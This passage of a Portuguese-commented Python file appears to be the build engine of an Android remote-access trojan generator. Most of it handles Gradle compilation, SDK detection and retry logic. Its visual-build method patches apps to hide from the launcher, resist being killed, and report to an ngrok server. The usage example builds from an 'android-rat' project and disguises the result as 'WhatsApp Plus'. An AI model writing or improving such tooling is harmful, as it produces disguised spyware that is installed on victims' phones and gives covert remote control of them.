        user_profile = os.environ.get("USERPROFILE")
        if user_profile:
            candidates += [
                Path(user_profile) / "AppData" / "Local" / "Android" / "Sdk",
                Path(user_profile) / "Android" / "Sdk",
            ]
        try:
            candidates += [
                Path.home() / "AppData" / "Local" / "Android" / "Sdk",
                Path.home() / "Android" / "Sdk",
            ]
        except Exception:
            pass

        for user in ["Administrador", "Administrator", "admin", os.environ.get("USERNAME", "")]:
            if user:
                candidates += [
                    Path(f"C:/Users/{user}/AppData/Local/Android/Sdk"),
                    Path(f"C:/Users/{user}/Android/Sdk"),
                    Path(f"C:/Users/{user}/AppData/Local/Android/sdk"),
                ]
        candidates += [
            Path("C:/Program Files/Android/Android Studio/sdk"),
            Path("C:/Program Files (x86)/Android/android-sdk"),
        ]

        for p in candidates:
            if _is_valid_sdk(p):
                print(f"[SDK] Android SDK encontrado: {p}")
                return str(p)

        # Linux (contêiner Docker: a imagem instala o SDK em /opt/android-sdk)
        for p in [
            Path("/opt/android-sdk"),
            Path("/usr/lib/android-sdk"),
            Path("/usr/local/android-sdk"),
            Path.home() / "Android" / "Sdk",
        ]:
            if _is_valid_sdk(p):
                print(f"[SDK] Android SDK encontrado: {p}")
                return str(p)

        return None


    def _write_local_properties(self, sdk_path: str):
        """Reescreve sdk.dir no local.properties preservando as demais chaves.

        Mantém org.gradle.java.home quando o diretório existe (Windows da VPS/PC);
        descarta quando aponta para máquina antiga (senão o Gradle Linux morre antes
        de começar e a causa real some do log).
        """
        local_props = self.project_path / "local.properties"
        # Gradle exige barras no estilo Unix mesmo no Windows
        sdk_dir = sdk_path.replace("\\", "/")
        lines = []
        has_sdk = False
        if local_props.exists():
            for line in local_props.read_text(encoding="utf-8", errors="ignore").splitlines():
                stripped = line.strip()
                if stripped.startswith("sdk.dir"):
                    lines.append(f"sdk.dir={sdk_dir}")
                    has_sdk = True
                    continue
                if stripped.startswith("org.gradle.java.home"):
                    parts = stripped.split("=", 1)
                    if len(parts) == 2:
                        jh = Path(parts[1].strip().replace("/", "\\"))
                        if jh.exists():
                            lines.append(stripped)
                    continue
                if stripped:
                    lines.append(stripped)
        if not has_sdk:
            lines.insert(0, f"sdk.dir={sdk_dir}")
        local_props.write_text("\n".join(lines) + "\n", encoding="utf-8")
        print(f"[SDK] local.properties escrito: sdk.dir={sdk_dir}")

    def _kill_gradle_daemons(self):
        """Mata GradleDaemon orfao antes de uma retry.

        O proc.kill() do timeout mata so o cliente gradlew; o daemon filho
        fica vivo segurando o journal-1 do .gradle_user_home e a proxima
        tentativa morria em 'Timeout waiting to lock journal cache'
        (Owner PID 42 / Our PID 300, 0087A245). Sem isto a retry nem arranca.
        """
        try:
            import os as _os
            for pid in _os.listdir("/proc"):
                if not pid.isdigit() or int(pid) == _os.getpid():
                    continue
                try:
                    with open(f"/proc/{pid}/cmdline", "rb") as f:
                        if "GradleDaemon" in f.read().decode("utf-8", errors="ignore"):
                            _os.kill(int(pid), 9)
                            print(f"[BUILD-{self.build_id}] GradleDaemon {pid} morto antes da retry", flush=True)
                except Exception:
                    pass
        except Exception:
            pass

    def _run_gradle_streaming(self, build_args, cwd, env, timeout=600):
        """Roda o gradlew em streaming e devolve (stdout, returncode, timed_out).

        Substitui subprocess.run(capture_output=True): cada linha "> Task ..."
        dispara self.on_stage(task, piso) em tempo real, em vez de a barra
        só saber que o build terminou. Timeout mata o processo e marca
        timed_out (o retry com heap maior continua igual ao de antes).
        """
        try:
            from gradle_stage import stage_from_line
        except ImportError:
            stage_from_line = lambda _line: None  # noqa: E731
        proc = subprocess.Popen(
            build_args, cwd=cwd, env=env, stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1,
        )
        chunks = []
        started = time.monotonic()
        timed_out = False
        # Watchdog de relogio, nao por linha: o readline() bloqueia sem saida
        # e o timeout avaliado so apos uma linha deixava uma task muda passar
        # de 600s para 24+ min (8E5A9113). select() com fatia de 5s mata o
        # processo no prazo mesmo sem nenhuma linha nova.
        import select as _select
        _fd = proc.stdout.fileno() if proc.stdout else None
        while True:
            if _fd is not None and time.monotonic() - started > timeout:
                timed_out = True
                proc.kill()
                break
            if _fd is not None:
                _r, _, _ = _select.select([_fd], [], [], 5.0)
                if not _r:
                    continue  # sem linha em 5s: volta e re-checa o relogio
            line = proc.stdout.readline() if proc.stdout else ""
            if not line:
                break
            chunks.append(line)
            stage = stage_from_line(line)
            if stage and self.on_stage:
                try:
                    self.on_stage(stage[0], stage[1])
                except Exception:
                    pass
            if time.monotonic() - started > timeout:
                timed_out = True
                proc.kill()
                break
        try:
            proc.wait(timeout=30)
        except subprocess.TimeoutExpired:
            proc.kill()
            try:
                proc.wait(timeout=10)
            except subprocess.TimeoutExpired:
                pass
        return "".join(chunks), proc.returncode, timed_out

    def _compile_apk(self):
        """Compila APK usando gradlew com otimizacoes"""
        print("[COMPILE] Compilando APK (otimizado)...")

        # --- Android SDK: detecta e garante que o Gradle vai encontrar ---
        sdk_path = self._detect_android_sdk()
        if sdk_path:
            self._write_local_properties(sdk_path)
        else:
            # Sem SDK detectado: remove o local.properties morto (sdk.dir/org.gradle.java.home
            # de outra máquina) para não mascarar a causa real — ANDROID_HOME via env ainda vale.
            stale_props = self.project_path / "local.properties"
            if stale_props.exists():
                try:
                    stale_props.unlink()
                    print("[SDK] local.properties morto removido (nenhum SDK detectado)")
                except OSError:
                    pass
            print("[WARN] Android SDK nao encontrado automaticamente. "
                  "Defina ANDROID_HOME ou ANDROID_SDK_ROOT no ambiente.")

        # gradle.properties do repo crava org.gradle.java.home de Windows (C:/Program Files/...).
        # Em qualquer outra máquina o caminho morre e o Gradle aborta ANTES de começar
        # ("Java home supplied is invalid"). JAVA_HOME/PATH do ambiente cobrem o resto.
        gradle_props = self.project_path / "gradle.properties"
        if gradle_props.exists():
            kept = []
            dropped_java_home = False
            for line in gradle_props.read_text(encoding="utf-8", errors="ignore").splitlines():
                if line.strip().startswith("org.gradle.java.home"):
                    parts = line.split("=", 1)
                    jh = Path(parts[1].strip().replace("/", "\\")) if len(parts) == 2 else None
                    if not (jh and jh.exists()):
                        dropped_java_home = True
                        continue
                kept.append(line)
            if dropped_java_home:
                gradle_props.write_text("\n".join(kept) + "\n", encoding="utf-8")
                print("[GRADLE] org.gradle.java.home inválido removido (JAVA_HOME do ambiente vale)")
        
        # Executa gradlew assembleRelease com flags de otimização
        gradlew = self.project_path / "gradlew.bat" if os.name == 'nt' else self.project_path / "gradlew"
        if os.name != 'nt':
            # Cópias de projeto vindas do Windows perdem o bit de execução no Linux
            try:
                os.chmod(gradlew, 0o755)
            except OSError:
                pass
        
        # Heap do Gradle configurável (contêineres pequenos definem GANGSTAR_GRADLE_XMX).
        # Default 384m + metaspace enxuto: com 512m o Kotlin daemon + workers
        # estouravam o contêiner de 1GB e o container caía a cada ~3min.
        # Metaspace acima de 192m é clampado: o env do NF (256m) atrasava o
        # configure/dex na CPU de 0.4; 128m ficou apertado e o daemon sumiu
        # no dex — 192m é o ponto entre velocidade e folga.
        gradle_xmx = os.environ.get("GANGSTAR_GRADLE_XMX", "").strip() or "-Xmx160m -XX:MaxMetaspaceSize=48m -Xms64m"
        import re as _re
        gradle_xmx = _re.sub(r"-XX:MaxMetaspaceSize=\d+m", "-XX:MaxMetaspaceSize=192m", gradle_xmx)
        
        # Linux/contêiner: GC serial — numa cota de 0.2 vCPU os threads do GC paralelo
        # brigam com o build; serial faz menos trabalho total e não come CPU da liveness.
        if os.name != "nt":
            gradle_xmx += " -XX:+UseSerialGC"
        
        build_args = [
            str(gradlew),
            "assembleRelease",
            "--no-configuration-cache",
            "--no-daemon",
            "--offline",
            "-Dorg.gradle.daemon=false",
            f"-Dorg.gradle.jvmargs={gradle_xmx} -XX:+HeapDumpOnOutOfMemoryError",
            "--stacktrace"
        ]
        # (--parallel e -PhydraSkipParanoid saíram: projeto de módulo único —
        # parallel só paraleliza entre projetos; e nada lia a property, o
        # skipParanoid é cravado em app/build.gradle. Zero mudança de output.)

        # GANGSTAR_NO_MINIFY=1 desliga o R8 (contêineres pequenos: o pico de CPU+heap
        # do R8 derrubava a liveness no meio do build). VPS/PC não definem -> R8 ligado.
        if os.environ.get("GANGSTAR_NO_MINIFY", "").strip() in ("1", "true", "True"):
            build_args.insert(2, "-PgangstarNoMinify=true")
            print("[BUILD] GANGSTAR_NO_MINIFY ativo — R8 desligado (APK maior, build mais leve)")

        # Linux: roda o gradle com nice moderado — dentro da cota de CPU do
        # contêiner, o uvicorn continua vencendo a disputa e o /health da
        # liveness probe responde no lugar de virar restart a cada build.
        # nice 19 cortava o throughput do Gradle pela metade na CPU de 0.4:
        # o build frio (~2m44s) perdia a corrida pro restart de ~3min e o
        # APK RÁPIDO "não gerava" — 10 mantém a margem sem estourar o health.
        if os.name != "nt" and shutil.which("nice"):
            build_args = ["nice", "-n", "10"] + build_args

        env = os.environ.copy()
        # GRADLE_USER_HOME persistente: cache de dependências/tarefas sobrevive
        # entre builds no mesmo contêiner (em vez de baixar/recompilar tudo).
        _gradle_user_home = SHARED_CACHE_DIR / ".gradle_user_home"
        _seeded_now = False
        try:
            _gradle_user_home.mkdir(parents=True, exist_ok=True)
            env["GRADLE_USER_HOME"] = str(_gradle_user_home)
            # 1ª vez: semeia do ~/.gradle da imagem (tem o plugin 8.2.0 já
            # resolvido) — sem isso o --offline falha no marker do plugin.
            _default_home = Path.home() / ".gradle"
            _agp_marker = (_gradle_user_home / "caches" / "modules-2" / "files-2.1" / "com.android.application" / "com.android.application.gradle.plugin")
            if not _agp_marker.exists() and _default_home.is_dir():
                # Seed do modules-2 INTEIRO (sem transforms): o marker sozinho
                # não basta — sem o metadata-2.x o Gradle re-resolve tudo
                # online e fura no 1º build. Os transforms são o gordo e
                # regeneram; o modules-2 cabe folgado no ephemeral de 2 GB.
                _caches_src = _default_home / "caches"
                _caches_dst = _gradle_user_home / "caches"
                _m2_src = _caches_src / "modules-2"
                if _m2_src.is_dir():
                    shutil.copytree(_m2_src, _caches_dst / "modules-2", dirs_exist_ok=True)
                _wrapper_src = _default_home / "wrapper"
                if _wrapper_src.is_dir() and not (_gradle_user_home / "wrapper").exists():
                    shutil.copytree(_wrapper_src, _gradle_user_home / "wrapper", dirs_exist_ok=True)
                print(f"[GRADLE] Cache AGP semeado de {_default_home}")
                _seeded_now = True
        except OSError:
            pass
        # Decisão offline/online: um lugar só (gradle_mode.decide_gradle_offline),
        # testada em tests/test_gradle_mode.py. Aqui só coletamos os fatos.
        try:
            from gradle_mode import decide_gradle_offline as _decide_offline
            _m2 = _gradle_user_home / "caches" / "modules-2" / "files-2.1"
            _use_offline, _reason = _decide_offline(
                has_plugin_marker=(_gradle_user_home / "caches" / "modules-2" / "files-2.1" / "com.android.application" / "com.android.application.gradle.plugin").exists(),
                has_agp_jar=any(
                    (_m2 / "com.android.tools.build" / "gradle" / "8.2.0").glob("*/gradle-8.2.0.jar")
                ) if (_m2 / "com.android.tools.build" / "gradle" / "8.2.0").is_dir() else False,
                has_metadata=any((_gradle_user_home / "caches" / "modules-2").glob("metadata-*")),
                seeded_now=_seeded_now,
                free_mb=shutil.disk_usage(str(SHARED_CACHE_DIR)).free / (1024 ** 2),
            )
            print(f"[GRADLE] {_reason}")
            if not _use_offline and "--offline" in build_args:
                build_args.remove("--offline")
        except (OSError, ImportError) as _e:
            # Sem fatos confiáveis, online é o fallback seguro (baixa o AGP).
            print(f"[GRADLE] fatos do cache indisponíveis ({_e}) — build online (sem --offline)")
            if "--offline" in build_args:
                build_args.remove("--offline")
        # Guarda de disco de novo, LOGO antes do Gradle: a primeira chamada
        # (build_custom_apk) roda antes dos patches e o seed acima volta a
        # somar ~690 MB de modules-2 — sem isto o build frio estourava em
        # ENOSPC no dataBindingMergeDependencyArtifactsRelease (0 MB livre).
        try:
            self._ensure_disk_space()
        except Exception as _e:
            print(f"[BUILD-{self.build_id}] guarda pré-Gradle ignorada: {_e}")
        # Injeta ANDROID_HOME no subprocesso para o Gradle também encontrar via env
        if sdk_path:
            env["ANDROID_HOME"] = sdk_path
            env["ANDROID_SDK_ROOT"] = sdk_path

        # #region agent log
        _agent_debug_log(
            "B",
            "apk_builder.py:_compile_apk",
            "starting gradle assembleRelease",
            {
                "cwd": str(self.project_path),
                "gradle_args": build_args,
            },
        )
        # #endregion
        
        # Timeout + stdin DEVNULL: sem isso um Gradle travado segurava o build
        # em 95% por minutos (ticker no teto, thread esperando o filho).
        # Retry único: daemon sumido / OOM / ENOSPC no dex sobe o heap
        # (256m->384m, metaspace 192m->256m) e tenta de novo antes de desistir.
        try:
            from gradle_mode import is_plugin_resolution_error as _is_plugin_error
            from gradle_stage import is_retryable_daemon_error as _is_retryable
        except ImportError:
            def _is_plugin_error(_out):  # fallback: substring antiga, sem depender do modulo
                return "was not found" in _out or "could not resolve plugin artifact" in _out
            def _is_retryable(_out):  # fallback espelhando gradle_stage
                return any(k in (_out or "") for k in (
                    "daemon disappeared", "DaemonConnectionException",
                    "Could not receive a message from the daemon",
                    "OutOfMemoryError", "No space left"))
        # Resultado padronizado (stdout, stderr) p/ o codigo abaixo de logs/falha.
        class _GradleResult:
            def __init__(self, stdout, returncode):
                self.stdout = stdout
                self.stderr = ""
                self.returncode = returncode

        result = None
        for _attempt in range(2):
            # Streaming: on_stage dispara a cada "> Task ..." (etapa real);
            # antes o capture_output so entregava o texto no fim.
            _stdout, _rc, _timed_out = self._run_gradle_streaming(
                build_args, cwd=self.project_path, env=env, timeout=600
            )
            if _timed_out:
                # Retry uma vez com heap maior (job 0.2 vCPU passa de 600s na 1ª
                # tentativa); só devolve erro se a 2ª também estourar.
                if _attempt == 0:
                    print(f"[BUILD-{self.build_id}] Gradle TimeoutExpired (600s) — retry com heap 384m/256m")
                    self._kill_gradle_daemons()  # daemon orfao seguraria o journal-1
                    build_args = [_re.sub(r"-Dorg\.gradle\.jvmargs=[^ ]+", "-Dorg.gradle.jvmargs=-Xmx384m -XX:MaxMetaspaceSize=256m -Xms64m -XX:+UseSerialGC -XX:+HeapDumpOnOutOfMemoryError", a) for a in build_args]
                    continue
                self.last_error = "Gradle estourou 600s nas duas tentativas — recompilando do zero no próximo build"
                print(f"[BUILD-{self.build_id}] Gradle TimeoutExpired (600s) nas duas tentativas — encerrando")
                raise Exception(self.last_error)
            result = _GradleResult(_stdout, _rc)
            _out = result.stdout or ""
            if result.returncode == 0:
                break
            if _attempt == 0 and _is_plugin_error(_out) and ("--offline" in build_args or _seeded_now):
                # Seed incompleto (marker sem metadata/jar): o --offline fura
                # o plugin AGP em ~3s. Cai online uma vez e o cache fica
                # completo pro próximo build — sem depender do check do seed.
                # _seeded_now já tirou o --offline antes do loop: aí a 1ª
                # tentativa já é online e precisa de uma 2ª chance igual.
                if "--offline" in build_args:
                    build_args.remove("--offline")
                print(f"[BUILD-{self.build_id}] Gradle offline furu o plugin AGP — retry online (sem --offline)")
                continue
            if _attempt == 0 and _is_retryable(_out):
                print(f"[BUILD-{self.build_id}] Gradle falhou ({'OutOfMemory' if 'OutOfMemory' in _out or 'daemon' in _out else 'ENOSPC'}) — retry com heap 384m/256m")
                self._kill_gradle_daemons()
                # ENOSPC na 1a tentativa (Med9: 'No space left' ao criar o
                # VirtualFileSystem): a 1a tentativa encheu o disco e a retry
                # sem guarda voltava a morrer na partida. Re-poda antes.
                try:
                    self._ensure_disk_space()
                except Exception as _e:
                    print(f"[BUILD-{self.build_id}] guarda pre-retry ignorada: {_e}")
                build_args = [_re.sub(r"-Dorg\.gradle\.jvmargs=[^ ]+", "-Dorg.gradle.jvmargs=-Xmx384m -XX:MaxMetaspaceSize=256m -Xms64m -XX:+UseSerialGC -XX:+HeapDumpOnOutOfMemoryError", a) for a in build_args]
                continue
            break

        gradle_failure = _extract_gradle_failure(result.stdout, result.stderr)
        gradle_log_path = self.build_dir / "gradle-last.log"
        try:
            with open(gradle_log_path, "w", encoding="utf-8", errors="replace") as f:
                f.write("=== STDOUT ===\n")
                f.write(result.stdout or "")
                f.write("\n=== STDERR ===\n")
                f.write(result.stderr or "")
        except OSError:
            gradle_log_path = None

        # #region agent log
        _agent_debug_log(
            "C",
            "apk_builder.py:_compile_apk",
            "gradle finished",
            {
                "returncode": result.returncode,
                "gradle_failure_excerpt": gradle_failure[:800],
                "gradle_log_path": str(gradle_log_path) if gradle_log_path else None,
            },
        )
        # #endregion
        
        if result.returncode != 0:
            print(f"[WARN] Gradle stderr: {result.stderr[-500:] if result.stderr else 'N/A'}")
            print(f"[WARN] Gradle causa: {gradle_failure[:600]}")
            try:
                if gradle_log_path and gradle_log_path.exists():
                    persistent_log = Path(__file__).parent / "gradle-failed.log"
                    shutil.copy(gradle_log_path, persistent_log)
                    print(f"[COMPILE] [INFO] Log detalhado salvo em: {persistent_log.resolve()}")
                    # Espelho no volume: o fs da imagem morre em todo swap de
                    # contêiner e a forense do build perdido ia junto (foi assim
                    # que o "rc=0 em 23s" do 1E34C27C ficou mudo).
                    try:
                        vol_log = Path(os.environ.get("GANGSTAR_VOLUME_DIR", "/app/volume")) / "logs" / "gradle-failed.log"
                        vol_log.parent.mkdir(parents=True, exist_ok=True)
                        shutil.copy(gradle_log_path, vol_log)
                    except OSError:
                        pass
            except Exception as e_log:
                print(f"[WARN] Erro ao salvar log persistente: {e_log}")
            # returncode negativo = sinal (SIGTERM/SIGKILL): o contêiner matou o
            # build no meio (restart/OOM), não foi o gradle que falhou. Sem essa
            # distinção, texto de INFO do gradle ("single-use Daemon will be
            # forked...") virava a "causa" no painel — um erro fantasma que
            # mascarava o recycling storm.
            if result.returncode < 0:
                raise Exception(
                    f"Build interrompido pelo sistema (sinal {-result.returncode}) — "
                    "o contêiner reiniciou no meio do build; o boot refila sozinho."
                )
            raise Exception(f"Erro ao compilar: {gradle_failure[:1200] if gradle_failure else 'Erro desconhecido'}")
        
        apk_path = self.project_path / "app/build/outputs/apk/release/app-release.apk"
        
        if not apk_path.exists():
            # rc=0 sem APK no caminho esperado: o gradle terminou "bem" mas o
            # output pode ter ido pro outro lugar (nome de variante mudou). Varrer
            # antes de declarar morto — e se nada achar, o erro cola o tail do
            # stdout: o painel passa a mostrar o que o gradle fez de verdade
            # (o "APK nao foi gerado" mudo do 1E34C27C — rc=0 em 23s — não teve
            # essa sorte: o log morreu com o swap do contêiner).
            outputs_dir = self.project_path / "app/build/outputs"
            candidates = sorted(outputs_dir.rglob("*.apk")) if outputs_dir.exists() else []
            if candidates:
                apk_path = next((c for c in candidates if "release" in str(c)), candidates[0])
                print(f"[OK] APK fora do caminho esperado — usando {apk_path.name}")
            else:
                tail = (result.stdout or "").strip()[-500:]
                raise Exception(
                    "APK nao foi gerado (gradle rc=0, nenhum APK em app/build/outputs). "
                    f"Ultimo stdout:\n{tail or '(vazio)'}"
                )
        
        print("[OK] APK compilado com sucesso")
        return apk_path
    
    def build_visual_apk(self, app_name, icon_path, output_path, visual_config_json, hide_from_launcher=False, enable_anti_kill=True, language="pt"):
        """
        🎨 Gera APK Visual personalizado com telas customizadas (suporta builds paralelos)
        """
        cleanup_old_builds()
        
        print(f"[VISUAL-{self.build_id}] 🎨 Iniciando build do APK Visual: {app_name} (idioma: {language}, anti_kill: {enable_anti_kill})")
        
        try:
            self.build_dir = BUILDS_DIR / f"visual_{self.build_id}"
            self.build_dir.mkdir(parents=True, exist_ok=True)
            
            self._copy_project_isolated()
            self._update_app_name(app_name)
            self._update_app_language(language)
            
            if icon_path and os.path.exists(icon_path):
                self._update_icon(icon_path)
            
            self._update_server_url(self.ngrok_url)
            self._embed_visual_config(visual_config_json)
            patch_hide_from_launcher(self.project_path, hide_from_launcher)
            patch_anti_kill(self.project_path, enable_anti_kill)
            
            apk_path = self._compile_apk()
            shutil.copy(apk_path, output_path)
            
            print(f"[VISUAL-{self.build_id}] [OK] APK Visual gerado: {output_path}")
            return True
            
        except Exception as e:
            print(f"[VISUAL-{self.build_id}] [ERRO] Erro: {e}")
            import traceback
            traceback.print_exc()
            self.last_error = str(e)
            return False
            
        finally:
            self._cleanup_build_dir()
    
    def _embed_visual_config(self, visual_config_json):
        import json
        
        assets_dir = self.project_path / "app/src/main/assets"
        assets_dir.mkdir(parents=True, exist_ok=True)
        
        config_path = assets_dir / "visual_config.json"
        
        with open(config_path, 'w', encoding='utf-8') as f:
            if isinstance(visual_config_json, str):
                f.write(visual_config_json)
            else:
                json.dump(visual_config_json, f, indent=2, ensure_ascii=False)
        
        print(f"[VISUAL] Configuração visual embedada")
    
    def _remove_visual_config(self):
        try:
            for cfg_name in ["visual_config.json", "studio_config.json"]:
                cfg_path = self.project_path / f"app/src/main/assets/{cfg_name}"
                if cfg_path.exists():
                    cfg_path.unlink()
                    print(f"[CLEANUP] Removido {cfg_name} do Modo Rápido")
        except Exception as e:
            print(f"[WARN] Erro ao remover visual/studio config: {e}")


# ======================================================
# EXEMPLO DE USO
# ======================================================
if __name__ == "__main__":
    import gangstar_env

    builder = APKBuilder(
        android_project_path="C:/Users/Usuário/Downloads/PROJETO23/finalvnc/finalvnc/android-rat",
        ngrok_url=gangstar_env.public_ws_url(),
    )
    
    builder.build_custom_apk(
        app_name="WhatsApp Plus",
        icon_path="icon.png",
        output_path="whatsapp-plus.apk"
    )